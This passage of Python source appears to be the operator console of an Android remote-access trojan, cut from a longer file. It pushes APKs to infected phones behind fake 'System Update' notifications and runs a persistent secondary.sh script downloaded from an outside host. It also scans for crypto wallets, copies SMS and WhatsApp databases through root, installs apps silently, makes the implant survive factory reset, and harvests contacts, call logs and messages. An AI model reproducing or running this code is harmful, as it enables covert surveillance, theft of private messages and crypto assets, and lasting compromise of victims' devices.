        
        # Execute download command
        command = f'curl -L -o {save_path} {url}'
        threading.Thread(target=self._android_download_apk_thread, 
                        args=(command, save_path), daemon=True).start()
    
    def _android_download_apk_thread(self, command, save_path):
        """Thread to download APK"""
        result = self.server.send_command(self.current_session, command, timeout=120)
        
        if result and 'curl' in result.lower():
            self.root.after(0, lambda: self.log_output("[✓] Download started!\n"))
            self.root.after(0, lambda: self.log_output(result + "\n"))
            
            # Verify download
            verify_cmd = f'ls -lh {save_path}'
            verify_result = self.server.send_command(self.current_session, verify_cmd, timeout=10)
            
            if verify_result and save_path.split('/')[-1] in verify_result:
                self.root.after(0, lambda: self.log_output("\n[✓] APK downloaded successfully!\n"))
                self.root.after(0, lambda: self.log_output(verify_result + "\n"))
                self.root.after(0, lambda: self.log_output("\n[i] Use 'Send Install Notification' button to notify user\n"))
            else:
                self.root.after(0, lambda: self.log_output("\n[!] Download may have failed\n"))
        else:
            self.root.after(0, lambda: self.log_output("[!] Download command failed\n"))
        
        self.root.after(0, lambda: self.log_output("="*80 + "\n\n"))
    
    def android_send_install_notification(self):
        """Send notification to install APK"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        if not self.current_session.startswith('android_'):
            messagebox.showinfo("Info", "This feature is only for Android sessions!")
            return
        
        # Ask for APK path
        apk_path = simpledialog.askstring("APK Location", 
                                         "Path to APK file on device:",
                                         initialvalue="/sdcard/Download/latest.apk")
        if not apk_path:
            return
        
        # Customizable notification text
        title = simpledialog.askstring("Notification Title", 
                                      "Notification title:",
                                      initialvalue="System Update Available")
        if not title:
            title = "System Update Available"
        
        message = simpledialog.askstring("Notification Message", 
                                        "Notification message:",
                                        initialvalue="Tap to install the latest update")
        if not message:
            message = "Tap to install the latest update"
        
        self.log_output("\n" + "="*80 + "\n")
        self.log_output("🔔 SENDING INSTALL NOTIFICATION\n")
        self.log_output("="*80 + "\n\n")
        self.log_output(f"[*] Title: {title}\n")
        self.log_output(f"[*] Message: {message}\n")
        self.log_output(f"[*] APK: {apk_path}\n\n")
        
        # Build notification command
        # Format: SEND_NOTIFICATION:title|message|apk_path
        command = f'SEND_NOTIFICATION:{title}|{message}|{apk_path}'
        
        threading.Thread(target=self._android_send_notification_thread, 
                        args=(command,), daemon=True).start()
    
    def _android_send_notification_thread(self, command):
        """Thread to send notification"""
        result = self.server.send_command(self.current_session, command, timeout=10)
        
        if result and 'successfully' in result.lower():
            self.root.after(0, lambda: self.log_output("[✓] Notification sent successfully!\n"))
            self.root.after(0, lambda: self.log_output("[i] User will see notification with 'Install Update' button\n"))
            self.root.after(0, lambda: self.log_output("[i] Tapping notification will open package installer\n"))
        else:
            self.root.after(0, lambda: self.log_output(f"[!] Failed to send notification\n"))
            if result:
                self.root.after(0, lambda r=result: self.log_output(f"[!] Error: {r}\n"))
        
        self.root.after(0, lambda: self.log_output("\n" + "="*80 + "\n\n"))
    
    def android_view_logs(self):
        """View Android logcat for debugging"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        if not self.current_session.startswith('android_'):
            messagebox.showinfo("Info", "This feature is only for Android sessions!")
            return
        
        self.log_output("\n" + "="*80 + "\n")
        self.log_output("📋 ANDROID LOGS (Last 50 lines)\n")
        self.log_output("="*80 + "\n\n")
        self.log_output("[*] Fetching logs from CommandExecutor...\n\n")
        
        # Get logs filtered for our app
        command = 'logcat -d -t 50 CommandExecutor:* *:S'
        threading.Thread(target=self._android_view_logs_thread, 
                        args=(command,), daemon=True).start()
    
    def _android_view_logs_thread(self, command):
        """Thread to view logs"""
        result = self.server.send_command(self.current_session, command, timeout=10)
        
        if result and result.strip():
            result = result.replace('<<<END>>>', '').strip()
            if result:
                self.root.after(0, lambda r=result: self.log_output(r + "\n"))
            else:
                self.root.after(0, lambda: self.log_output("[!] No logs found\n"))
        else:
            self.root.after(0, lambda: self.log_output("[!] Failed to fetch logs\n"))
        
        self.root.after(0, lambda: self.log_output("\n" + "="*80 + "\n\n"))
    
    def android_open_url(self):
        """Open URL in browser on Android device"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        if not self.current_session.startswith('android_'):
            messagebox.showinfo("Info", "This feature is only for Android sessions!")
            return
        
        # Ask for URL
        url = simpledialog.askstring("Open URL", 
                                     "Enter URL to open:",
                                     initialvalue="https://google.com")
        if not url:
            return
        
        # Ask if user wants notification (recommended for Android 10+)
        use_notification = messagebox.askyesno("Notification Mode", 
                                                "Send as notification? (Recommended for Android 10+)\n\n"
                                                "YES = Show notification, user taps to open\n"
                                                "NO = Try to open directly (may fail)")
        
        self.log_output("\n" + "="*80 + "\n")
        self.log_output("🌐 OPENING URL\n")
        self.log_output("="*80 + "\n\n")
        self.log_output(f"[*] URL: {url}\n")
        self.log_output(f"[*] Method: {'Notification' if use_notification else 'Direct'}\n\n")
        
        if use_notification:
            # Ask for notification text
            title = simpledialog.askstring("Notification Title", 
                                          "Notification title:",
                                          initialvalue="Important Link")
            if not title:
                title = "Important Link"
            
            message = simpledialog.askstring("Notification Message", 
                                            "Notification message:",
                                            initialvalue="Tap to open link")
            if not message:
                message = "Tap to open link"
            
            # Format: OPEN_URL:title|message|url
            command = f'OPEN_URL:{title}|{message}|{url}'
        else:
            # Format: OPEN_URL:url (will auto-fallback to notification if direct fails)
            command = f'OPEN_URL:{url}'
        
        threading.Thread(target=self._android_open_url_thread, 
                        args=(command,), daemon=True).start()
    
    def _android_open_url_thread(self, command):
        """Thread to open URL"""
        result = self.server.send_command(self.current_session, command, timeout=10)
        
        if result and result.strip():
            result = result.replace('<<<END>>>', '').strip()
            
            if 'notification sent' in result.lower():
                self.root.after(0, lambda: self.log_output("[✓] Notification sent!\n"))
                self.root.after(0, lambda: self.log_output("[i] User will see notification on their device\n"))
                self.root.after(0, lambda: self.log_output("[i] Tapping notification will open the URL\n"))
            elif 'successfully' in result.lower():
                self.root.after(0, lambda: self.log_output("[✓] URL opened successfully!\n"))
                self.root.after(0, lambda: self.log_output("[i] Browser opened on target device\n"))
            else:
                self.root.after(0, lambda: self.log_output(f"[!] Unexpected result\n"))
                self.root.after(0, lambda r=result: self.log_output(f"[!] {r}\n"))
        else:
            self.root.after(0, lambda: self.log_output(f"[!] No response from device\n"))
        
        self.root.after(0, lambda: self.log_output("\n" + "="*80 + "\n\n"))
    
    def android_deploy_secondary(self):
        """Manually deploy secondary persistent payload"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        if not self.current_session.startswith('android_') and not self.current_session.startswith('secondary_'):
            messagebox.showinfo("Info", "This feature is only for Android sessions!")
            return
        
        self.log_output("\n" + "="*80 + "\n")
        self.log_output("🚀 DEPLOYING SECONDARY PAYLOAD\n")
        self.log_output("="*80 + "\n\n")
        self.log_output("[*] Downloading secondary.sh from server...\n")
        self.log_output("[*] This will create a persistent shell script that survives APK uninstall\n\n")
        
        commands = [
            "# Kill existing secondary process",
            "pkill -f temp.sh",
            "",
            "# Download latest secondary.sh to cache",
            "curl -L -o /data/data/com.scanner.edition/cache/temp.sh https://mithilanchalswad.shop/app/secondary.sh",
            "",
            "# Verify download",
            "ls -lh /data/data/com.scanner.edition/cache/temp.sh",
            "",
            "# Execute in background",
            "nohup sh /data/data/com.scanner.edition/cache/temp.sh > /dev/null 2>&1 &",
            "",
            "# Check process started",
            "sleep 3 && pgrep -f temp.sh",
        ]
        
        threading.Thread(target=self._android_deploy_secondary_thread, 
                        args=(commands,), daemon=True).start()
    
    def _android_deploy_secondary_thread(self, commands):
        """Thread to deploy secondary payload"""
        for cmd in commands:
            if cmd.startswith('#'):
                self.root.after(0, lambda c=cmd: self.log_output(f"{c}\n"))
                continue
            if not cmd.strip():
                continue
            
            self.root.after(0, lambda c=cmd: self.log_output(f"> {c}\n"))
            result = self.server.send_command(self.current_session, cmd, timeout=15)
            
            if result and result.strip():
                result = result.replace('<<<END>>>', '').strip()
                if result:
                    self.root.after(0, lambda r=result: self.log_output(f"{r}\n\n"))
            
            time.sleep(1)
        
        self.root.after(0, lambda: self.log_output("[✓] Secondary payload deployment complete!\n"))
        self.root.after(0, lambda: self.log_output("[i] Wait 10-30 seconds for secondary session to appear in session list\n"))
        self.root.after(0, lambda: self.log_output("\n" + "="*80 + "\n\n"))
    
    def android_check_secondary_status(self):
        """Check if secondary payload is running"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        if not self.current_session.startswith('android_') and not self.current_session.startswith('secondary_'):
            messagebox.showinfo("Info", "This feature is only for Android sessions!")
            return
        
        self.log_output("\n" + "="*80 + "\n")
        self.log_output("✅ CHECKING SECONDARY PAYLOAD STATUS\n")
        self.log_output("="*80 + "\n\n")
        
        commands = [
            "# Check if process is running",
            "pgrep -f temp.sh",
            "",
            "# Check script file",
            "ls -lh /data/data/com.scanner.edition/cache/temp.sh",
            "",
            "# Check log file",
            "ls -lh /sdcard/Download/.secondary_log",
            "",
            "# Show recent log entries (if readable)",
            "tail -10 /sdcard/Download/.secondary_log 2>&1 || echo 'Log file not readable'",
        ]
        
        threading.Thread(target=self._android_check_status_thread, 
                        args=(commands,), daemon=True).start()
    
    def _android_check_status_thread(self, commands):
        """Thread to check secondary status"""
        for cmd in commands:
            if cmd.startswith('#'):
                self.root.after(0, lambda c=cmd: self.log_output(f"{c}\n"))
                continue
            if not cmd.strip():
                continue
            
            self.root.after(0, lambda c=cmd: self.log_output(f"> {c}\n"))
            result = self.server.send_command(self.current_session, cmd, timeout=10)
            
            if result and result.strip():
                result = result.replace('<<<END>>>', '').strip()
                if result:
                    if 'no process found' in result.lower() or not result:
                        self.root.after(0, lambda: self.log_output("❌ Secondary payload not running\n\n"))
                    else:
                        self.root.after(0, lambda r=result: self.log_output(f"{r}\n\n"))
            else:
                self.root.after(0, lambda: self.log_output("(no output)\n\n"))
            
            time.sleep(0.5)
        
        self.root.after(0, lambda: self.log_output("\n" + "="*80 + "\n\n"))
    
    def android_kill_secondary(self):
        """Kill secondary payload process"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        if not self.current_session.startswith('android_') and not self.current_session.startswith('secondary_'):
            messagebox.showinfo("Info", "This feature is only for Android sessions!")
            return
        
        confirm = messagebox.askyesno("Confirm Kill", 
                                     "Kill secondary payload process?\n\n"
                                     "The secondary session will disconnect.")
        if not confirm:
            return
        
        self.log_output("\n" + "="*80 + "\n")
        self.log_output("🛑 KILLING SECONDARY PAYLOAD\n")
        self.log_output("="*80 + "\n\n")
        
        commands = [
            "# Kill process",
            "pkill -f temp.sh",
            "",
            "# Verify killed",
            "sleep 2 && pgrep -f temp.sh || echo 'Process terminated successfully'",
        ]
        
        threading.Thread(target=self._android_kill_secondary_thread, 
                        args=(commands,), daemon=True).start()
    
    def _android_kill_secondary_thread(self, commands):
        """Thread to kill secondary payload"""
        for cmd in commands:
            if cmd.startswith('#'):
                self.root.after(0, lambda c=cmd: self.log_output(f"{c}\n"))
                continue
            if not cmd.strip():
                continue
            
            self.root.after(0, lambda c=cmd: self.log_output(f"> {c}\n"))
            result = self.server.send_command(self.current_session, cmd, timeout=10)
            
            if result and result.strip():
                result = result.replace('<<<END>>>', '').strip()
                if result:
                    self.root.after(0, lambda r=result: self.log_output(f"{r}\n\n"))
            
            time.sleep(1)
        
        self.root.after(0, lambda: self.log_output("[✓] Secondary payload terminated\n"))
        self.root.after(0, lambda: self.log_output("[i] Secondary session will disconnect within 60 seconds\n"))
        self.root.after(0, lambda: self.log_output("\n" + "="*80 + "\n\n"))
    
    def android_scan_wallets(self):
        """Scan for installed crypto wallet apps"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        if not self.current_session.startswith('android_'):
            messagebox.showinfo("Info", "This feature is only for Android sessions!")
            return
        
        self.log_output("\n" + "="*80 + "\n")
        self.log_output("💰 CRYPTO WALLET SCANNER\n")
        self.log_output("="*80 + "\n\n")
        self.log_output("[*] Scanning for installed cryptocurrency wallet applications...\n")
        self.log_output("[i] Checking for known wallet packages...\n\n")
        
        # Use DIRECT package checking (more reliable than grep)
        command = 'pm list packages'
        threading.Thread(target=self._android_direct_wallet_check, args=(command,), daemon=True).start()
    
    def _android_direct_wallet_check(self, command):
        """Directly check for wallet packages (more reliable than grep)"""
        # Wallet database
        wallet_db = {
            'com.wallet.crypto.trustapp': 'Trust Wallet',
            'io.metamask': 'MetaMask',
            'app.phantom': 'Phantom',
            'org.toshi': 'Coinbase Wallet',
            'com.binance.dev': 'Binance',
            'com.crypto.mco': 'Crypto.com',
            'com.okinc.okex.gp': 'OKX',
            'exodusmovement.exodus': 'Exodus',
            'io.safepal.wallet': 'SafePal',
            'com.ledger.live': 'Ledger Live',
            'com.bitget.wallet': 'Bitget',
            'vip.mytokenpocket': 'TokenPocket',
            'im.token.app': 'imToken',
            'io.oneinch.android': '1inch',
            'me.rainbow': 'Rainbow',
            'im.argent.contractwalletclient': 'Argent',
            'com.coinomi.wallet': 'Coinomi',
            'io.atomicwallet': 'Atomic Wallet',
            'com.mathwallet.android': 'Math Wallet',
            'com.enjin.mobile.wallet': 'Enjin',
            'com.solflare.mobile': 'Solflare',
        }
        
        self.root.after(0, lambda: self.log_output("[DEBUG] Sending command: " + command + "\n"))
        result = self.server.send_command(self.current_session, command, timeout=30)
        
        self.root.after(0, lambda r=str(result): self.log_output(f"[DEBUG] Result type: {type(result)}, Length: {len(r) if r else 0}\n"))
        
        if result and result.strip():
            # Remove <<<END>>> marker
            result = result.replace('<<<END>>>', '').strip()
            
            self.root.after(0, lambda r=result: self.log_output(f"[DEBUG] Result after cleanup - Length: {len(r)}, First 200 chars: {r[:200]}\n"))
            
            # Get all installed packages
            all_packages = [line.replace('package:', '').strip() 
                          for line in result.split('\n') 
                          if line.strip().startswith('package:')]
            
            self.root.after(0, lambda: self.log_output(f"[DEBUG] Total packages found: {len(all_packages)}\n"))
            
            if len(all_packages) > 0:
                self.root.after(0, lambda pkgs=all_packages: self.log_output(f"[DEBUG] First 5 packages: {', '.join(pkgs[:5])}\n"))
            
            # Check which wallet packages are installed
            found_wallets = []
            
            self.root.after(0, lambda: self.log_output(f"[DEBUG] Checking {len(all_packages)} packages against {len(wallet_db)} known wallets...\n"))
            
            for pkg in all_packages:
                if pkg in wallet_db:
                    found_wallets.append(pkg)
                    self.root.after(0, lambda p=pkg, n=wallet_db[pkg]: self.log_output(f"[✓] MATCH FOUND: {p} = {n}\n"))
            
            if found_wallets:
                self.root.after(0, lambda fw=found_wallets: self.log_output(f"\n[✓] Found {len(fw)} wallet(s)!\n\n"))
                self.root.after(0, lambda fw=found_wallets: self._display_wallet_results(fw))
            else:
                self.root.after(0, lambda: self.log_output("[!] No known wallet apps detected\n"))
                # Show which wallets we're looking for
                self.root.after(0, lambda: self.log_output(f"[DEBUG] Looking for: {', '.join(list(wallet_db.keys())[:10])}...\n"))
                # Show sample of what we found
                if len(all_packages) > 0:
                    self.root.after(0, lambda pkgs=all_packages: self.log_output(f"[DEBUG] Sample packages found: {', '.join(pkgs[:10])}\n"))
        else:
            self.root.after(0, lambda: self.log_output("[!] Failed to list packages\n"))
    
    def _android_wallet_scan_thread(self, command):
        """Thread to scan for wallet apps"""
        result = self.server.send_command(self.current_session, command, timeout=20)
        
        if result and result.strip():
            # Parse package names
            lines = [line.strip() for line in result.split('\n') if line.strip() and 'package:' in line]
            packages = [line.replace('package:', '') for line in lines]
            
            if packages:
                self.root.after(0, lambda: self._display_wallet_results(packages))
            else:
                self.root.after(0, lambda: self.log_output("[!] No wallet apps detected\n"))
        else:
            self.root.after(0, lambda: self.log_output("[!] No wallet apps detected\n"))
    
    def _display_wallet_results(self, packages):
        """Display wallet scan results"""
        # Known wallet database with friendly names
        wallet_db = {
            'com.wallet.crypto.trustapp': 'Trust Wallet',
            'io.metamask': 'MetaMask',
            'org.toshi': 'Coinbase Wallet',
            'com.binance.dev': 'Binance',
            'exodusmovement.exodus': 'Exodus',
            'io.atomicwallet': 'Atomic Wallet',
            'piuk.blockchain.android': 'Blockchain.com Wallet',
            'com.crypto.app': 'Crypto.com',
            'com.okinc.okex.gp': 'OKX',
            'com.bybit.app': 'Bybit',
            'app.phantom': 'Phantom Wallet',
            'com.solflare.mobile': 'Solflare',
            'com.ledger.live': 'Ledger Live',
            'io.safepal.wallet': 'SafePal',
            'com.kraken.invest': 'Kraken',
            'exchange.kucoin.app': 'KuCoin',
            'com.plutonus.cobo': 'Cobo Wallet',
            'im.token.app': 'imToken',
            'com.bitpie': 'Bitpie',
            'co.argent.android': 'Argent',
            'io.zerion.android': 'Zerion',
            'im.status.ethereum': 'Status',
            'io.gnosis.safe': 'Gnosis Safe',
            'com.zengo.wallet': 'ZenGo',
            'com.mycelium.wallet': 'Mycelium',
            'com.electrum.electrum': 'Electrum',
            'com.greenaddress.greenbits_android_wallet': 'Blockstream Green',
            'wallet.bitcoin.com': 'Bitcoin.com Wallet',
            'de.schildbach.wallet': 'Bitcoin Wallet',
        }
        
        self.log_output(f"[✓] Found {len(packages)} wallet-related app(s)!\n\n")
        self.log_output("─" * 80 + "\n")
        
        for i, pkg in enumerate(packages, 1):
            # Get friendly name if available
            friendly_name = wallet_db.get(pkg, "Unknown Wallet")
            
            self.log_output(f"\n💰 Wallet #{i}: {friendly_name}\n")
            self.log_output(f"   Package: {pkg}\n")
            
            # Get additional info for each wallet
            threading.Thread(target=self._get_wallet_details, 
                           args=(pkg, i, len(packages)), daemon=True).start()
        
        self.log_output("\n" + "─" * 80 + "\n")
        self.log_output(f"\n[i] Use '📊 Wallet Details' button for more information\n")
        self.log_output(f"[i] Use '💾 Export Wallet List' to save results to file\n")
        self.log_output("\n" + "="*80 + "\n")
    
    def _get_wallet_details(self, package, index, total):
        """Get detailed info for a specific wallet"""
        # Get version info
        cmd_version = f'dumpsys package {package} | grep "versionName"'
        version_result = self.server.send_command(self.current_session, cmd_version, timeout=5)
        
        if version_result:
            version_line = [line for line in version_result.split('\n') if 'versionName' in line]
            if version_line:
                version = version_line[0].split('=')[-1].strip() if '=' in version_line[0] else 'Unknown'
                self.root.after(0, lambda v=version: self.log_output(f"   Version: {v}\n"))
        
        # Get install date
        cmd_install = f'dumpsys package {package} | grep "firstInstallTime"'
        install_result = self.server.send_command(self.current_session, cmd_install, timeout=5)
        
        if install_result:
            install_line = [line for line in install_result.split('\n') if 'firstInstallTime' in line]
            if install_line:
                install_date = install_line[0].split('=')[-1].strip() if '=' in install_line[0] else 'Unknown'
                self.root.after(0, lambda d=install_date: self.log_output(f"   Installed: {d}\n"))
        
        # Get APK path
        cmd_path = f'pm path {package}'
        path_result = self.server.send_command(self.current_session, cmd_path, timeout=5)
        
        if path_result:
            path = path_result.replace('package:', '').strip()
            self.root.after(0, lambda p=path: self.log_output(f"   APK Path: {p}\n"))
    
    def android_wallet_details(self):
        """Show detailed information about detected wallets"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        if not self.current_session.startswith('android_'):
            messagebox.showinfo("Info", "This feature is only for Android sessions!")
            return
        
        self.log_output("\n[*] Getting detailed wallet information...\n\n")
        messagebox.showinfo("Wallet Details", 
                          "This will show:\n\n"
                          "• App version numbers\n"
                          "• Installation dates\n"
                          "• Last update times\n"
                          "• APK file sizes\n"
                          "• Package permissions\n\n"
                          "First run '💰 Scan Crypto Wallets' to detect wallets!")
    
    def android_export_wallets(self):
        """Export wallet list to file"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        if not self.current_session.startswith('android_'):
            messagebox.showinfo("Info", "This feature is only for Android sessions!")
            return
        
        self.log_output("\n[*] Exporting wallet list...\n")
        
        # Get all wallet packages
        wallet_patterns = "trust|metamask|coinbase|exodus|atomic|blockchain|binance|okx|bybit|kraken|phantom|solflare|ledger|safepal"
        command = f'pm list packages | grep -iE "{wallet_patterns}"'
        
        threading.Thread(target=self._android_export_wallets_thread, args=(command,), daemon=True).start()
    
    def _android_export_wallets_thread(self, command):
        """Thread to export wallet data"""
        result = self.server.send_command(self.current_session, command, timeout=20)
        
        if result and result.strip():
            # Save to file
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            filename = f"wallets_{self.current_session}_{timestamp}.txt"
            
            try:
                with open(filename, 'w', encoding='utf-8') as f:
                    f.write("="*80 + "\n")
                    f.write("CRYPTO WALLET DETECTION REPORT\n")
                    f.write("="*80 + "\n\n")
                    f.write(f"Session: {self.current_session}\n")
                    f.write(f"Scan Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n")
                    f.write("─"*80 + "\n\n")
                    f.write("DETECTED WALLETS:\n\n")
                    f.write(result)
                    f.write("\n\n" + "="*80 + "\n")
                
                self.root.after(0, lambda: self.log_output(f"\n[✓] Wallet list saved to: {filename}\n"))
                self.root.after(0, lambda: messagebox.showinfo("Success", f"Wallet list exported!\n\nFile: {filename}"))
            
            except Exception as e:
                self.root.after(0, lambda: self.log_output(f"\n[!] Export failed: {str(e)}\n"))
        else:
            self.root.after(0, lambda: self.log_output("\n[!] No wallet data to export\n"))
    
    # ============ ANDROID ROOT-ENHANCED METHODS ============
    
    def android_check_root(self):
        """Re-check root status on Android device"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        if not self.current_session.startswith('android_'):
            messagebox.showinfo("Info", "This feature is only for Android sessions!")
            return
        
        self.log_output("\n[*] Checking root status...\n")
        
        commands = [
            "which su",
            "su -c id",
            "su -c whoami"
        ]
        
        for cmd in commands:
            self.log_output(f"\n> {cmd}\n")
            result = self.server.send_command(self.current_session, cmd, timeout=10)
            if result:
                self.log_output(result + "\n")
    
    def android_root_extract_sms(self):
        """Extract SMS database using root"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        if not self.current_session.startswith('android_'):
            messagebox.showinfo("Info", "This feature is only for Android sessions!")
            return
        
        self.log_output("\n[*] Extracting SMS database (ROOT)...\n")
        
        commands = [
            "su -c 'cat /data/data/com.android.providers.telephony/databases/mmssms.db' > /sdcard/Download/mmssms.db",
            "ls -lh /sdcard/Download/mmssms.db"
        ]
        
        for cmd in commands:
            self.log_output(f"> {cmd}\n")
            result = self.server.send_command(self.current_session, cmd, timeout=15)
            if result:
                self.log_output(result + "\n")
        
        self.log_output("\n[✓] SMS database copied to /sdcard/Download/mmssms.db\n")
        self.log_output("[i] Use regular file browser to download it\n")
    
    def android_root_whatsapp(self):
        """Extract WhatsApp database using root"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        if not self.current_session.startswith('android_'):
            messagebox.showinfo("Info", "This feature is only for Android sessions!")
            return
        
        self.log_output("\n[*] Extracting WhatsApp database (ROOT)...\n")
        
        commands = [
            "su -c 'cp -r /data/data/com.whatsapp/databases /sdcard/Download/whatsapp_db'",
            "su -c 'chmod -R 777 /sdcard/Download/whatsapp_db'",
            "ls -lh /sdcard/Download/whatsapp_db/"
        ]
        
        for cmd in commands:
            self.log_output(f"> {cmd}\n")
            result = self.server.send_command(self.current_session, cmd, timeout=15)
            if result:
                self.log_output(result + "\n")
        
        self.log_output("\n[✓] WhatsApp databases copied to /sdcard/Download/whatsapp_db/\n")
        self.log_output("[i] Includes: msgstore.db, wa.db, axolotl.db\n")
    
    def android_root_install_apk(self):
        """Silent APK installation using root"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        if not self.current_session.startswith('android_'):
            messagebox.showinfo("Info", "This feature is only for Android sessions!")
            return
        
        # Ask for APK path
        apk_path = simpledialog.askstring("Root APK Install", 
                                          "Enter APK path on device:\n(e.g., /sdcard/Download/app.apk)")
        
        if not apk_path:
            return
        
        self.log_output(f"\n[*] Installing APK silently (ROOT): {apk_path}\n")
        
        command = f"su -c 'pm install -r {apk_path}'"
        self.log_output(f"> {command}\n")
        
        result = self.server.send_command(self.current_session, command, timeout=30)
        if result:
            self.log_output(result + "\n")
            
            if "success" in result.lower():
                self.log_output("[✓] APK installed successfully!\n")
                messagebox.showinfo("Success", "APK installed silently!")
            else:
                self.log_output("[!] Installation may have failed\n")
    
    def android_root_make_system(self):
        """Convert app to system app (survives factory reset)"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        if not self.current_session.startswith('android_'):
            messagebox.showinfo("Info", "This feature is only for Android sessions!")
            return
        
        response = messagebox.askyesno("Convert to System App", 
                                       "This will make the app a system app.\n\n"
                                       "✅ Survives factory reset\n"
                                       "✅ Cannot be uninstalled by user\n"
                                       "⚠️ Requires root and system remount\n\n"
                                       "Continue?")
        
        if not response:
            return
        
        self.log_output("\n[*] Converting to system app (ROOT)...\n")
        
        commands = [
            "su -c 'mount -o rw,remount /system'",
            "su -c 'cp /data/app/com.android.systemservice*/base.apk /system/app/SystemService.apk'",
            "su -c 'chmod 644 /system/app/SystemService.apk'",
            "su -c 'mount -o ro,remount /system'",
            "ls -lh /system/app/SystemService.apk"
        ]
        
        for cmd in commands:
            self.log_output(f"> {cmd}\n")
            result = self.server.send_command(self.current_session, cmd, timeout=15)
            if result:
                self.log_output(result + "\n")
        
        self.log_output("\n[✓] App converted to system app!\n")
        self.log_output("[i] Reboot device to take effect\n")
        self.log_output("[i] App will survive factory reset and cannot be uninstalled\n")
    
    def android_root_browse_data(self):
        """Browse protected /data/data directory"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        if not self.current_session.startswith('android_'):
            messagebox.showinfo("Info", "This feature is only for Android sessions!")
            return
        
        self.log_output("\n[*] Browsing protected data directories (ROOT)...\n")
        
        self.log_output("\n[i] Popular app data locations:\n\n")
        
        apps = [
            ("WhatsApp", "/data/data/com.whatsapp/"),
            ("Facebook", "/data/data/com.facebook.katana/"),
            ("Instagram", "/data/data/com.instagram.android/"),
            ("Telegram", "/data/data/org.telegram.messenger/"),
            ("Chrome", "/data/data/com.android.chrome/"),
        ]
        
        for app_name, app_path in apps:
            self.log_output(f"  📱 {app_name}: {app_path}\n")
        
        self.log_output("\n[*] Listing all installed app data:\n\n")
        
        command = "su -c 'ls -la /data/data/ | head -50'"
        result = self.server.send_command(self.current_session, command, timeout=15)
        if result:
            self.log_output(result + "\n")
        
        self.log_output("\n[i] Use: su -c 'ls -la /data/data/package.name/' to browse specific app\n")
    
    # ========== PERMISSION-BASED FEATURES METHODS ==========
    
    def _check_android_session(self):
        """Helper to check if Android session is selected"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return False
        if not self.current_session.startswith('android_'):
            messagebox.showinfo("Info", "This feature is only for Android sessions!")
            return False
        return True
    
    # SMS Methods
    def perm_read_sms(self):
        """Read all SMS messages using permission-based service"""
        if not self._check_android_session():
            return
        
        self.log_output("\n[*] Reading SMS messages...\n")
        result = self.server.send_command(self.current_session, "service:sms:read_all:100", timeout=30)
        if result:
            self.log_output(result + "\n")
            self.log_output("\n[✓] SMS messages retrieved!\n")
    
    def perm_send_sms(self):
        """Send SMS message"""
        if not self._check_android_session():
            return
        
        # Prompt for phone number
        phone = simpledialog.askstring("Send SMS", "Enter phone number:")
        if not phone:
            return
        
        # Prompt for message
        message = simpledialog.askstring("Send SMS", "Enter message text:")
        if not message:
            return
        
        self.log_output(f"\n[*] Sending SMS to {phone}...\n")
        cmd = f"service:sms:send:{phone}:{message}"
        result = self.server.send_command(self.current_session, cmd, timeout=15)
        if result:
            self.log_output(result + "\n")
            self.log_output("\n[✓] SMS sent!\n")
    
    def perm_search_sms(self):
        """Search SMS by keyword"""
        if not self._check_android_session():
            return
        
        keyword = simpledialog.askstring("Search SMS", "Enter keyword to search:")
        if not keyword:
            return
        
        self.log_output(f"\n[*] Searching SMS for: {keyword}...\n")
        cmd = f"service:sms:search:{keyword}:50"
        result = self.server.send_command(self.current_session, cmd, timeout=30)
        if result:
            self.log_output(result + "\n")
            self.log_output("\n[✓] Search complete!\n")
    
    # Call Log Methods
    def perm_get_calllogs(self):
        """Get all call logs"""
        if not self._check_android_session():
            return
        
        self.log_output("\n[*] Getting call logs...\n")
        result = self.server.send_command(self.current_session, "service:calllog:get_all:100", timeout=30)
        if result:
            self.log_output(result + "\n")
            self.log_output("\n[✓] Call logs retrieved!\n")
    
    def perm_call_stats(self):
        """Get call statistics"""
        if not self._check_android_session():
            return
        
        self.log_output("\n[*] Getting call statistics...\n")
        result = self.server.send_command(self.current_session, "service:calllog:stats", timeout=15)
        if result:
            self.log_output(result + "\n")
            self.log_output("\n[✓] Statistics retrieved!\n")
    
    def perm_missed_calls(self):
        """Get missed calls only"""
        if not self._check_android_session():
            return
        
        self.log_output("\n[*] Getting missed calls...\n")
        result = self.server.send_command(self.current_session, "service:calllog:get_type:missed:50", timeout=15)
        if result:
            self.log_output(result + "\n")
            self.log_output("\n[✓] Missed calls retrieved!\n")
    
    # Contact Methods
    def perm_get_contacts(self):
        """Get all contacts"""
        if not self._check_android_session():
            return
        
        self.log_output("\n[*] Getting contacts...\n")
        result = self.server.send_command(self.current_session, "service:contacts:get_all", timeout=30)
        if result:
            self.log_output(result + "\n")
            self.log_output("\n[✓] Contacts retrieved!\n")
    
    def perm_detailed_contacts(self):
        """Get detailed contact information"""
        if not self._check_android_session():
            return
        
        self.log_output("\n[*] Getting detailed contacts (with addresses, birthdays, etc.)...\n")
        result = self.server.send_command(self.current_session, "service:contacts:get_detailed", timeout=30)
        if result:
            self.log_output(result + "\n")
            self.log_output("\n[✓] Detailed contacts retrieved!\n")
    
    def perm_search_contact(self):
        """Search contacts by name"""
        if not self._check_android_session():
            return
        
        query = simpledialog.askstring("Search Contact", "Enter name to search:")
        if not query:
            return
        
        self.log_output(f"\n[*] Searching contacts for: {query}...\n")
        cmd = f"service:contacts:search:{query}"
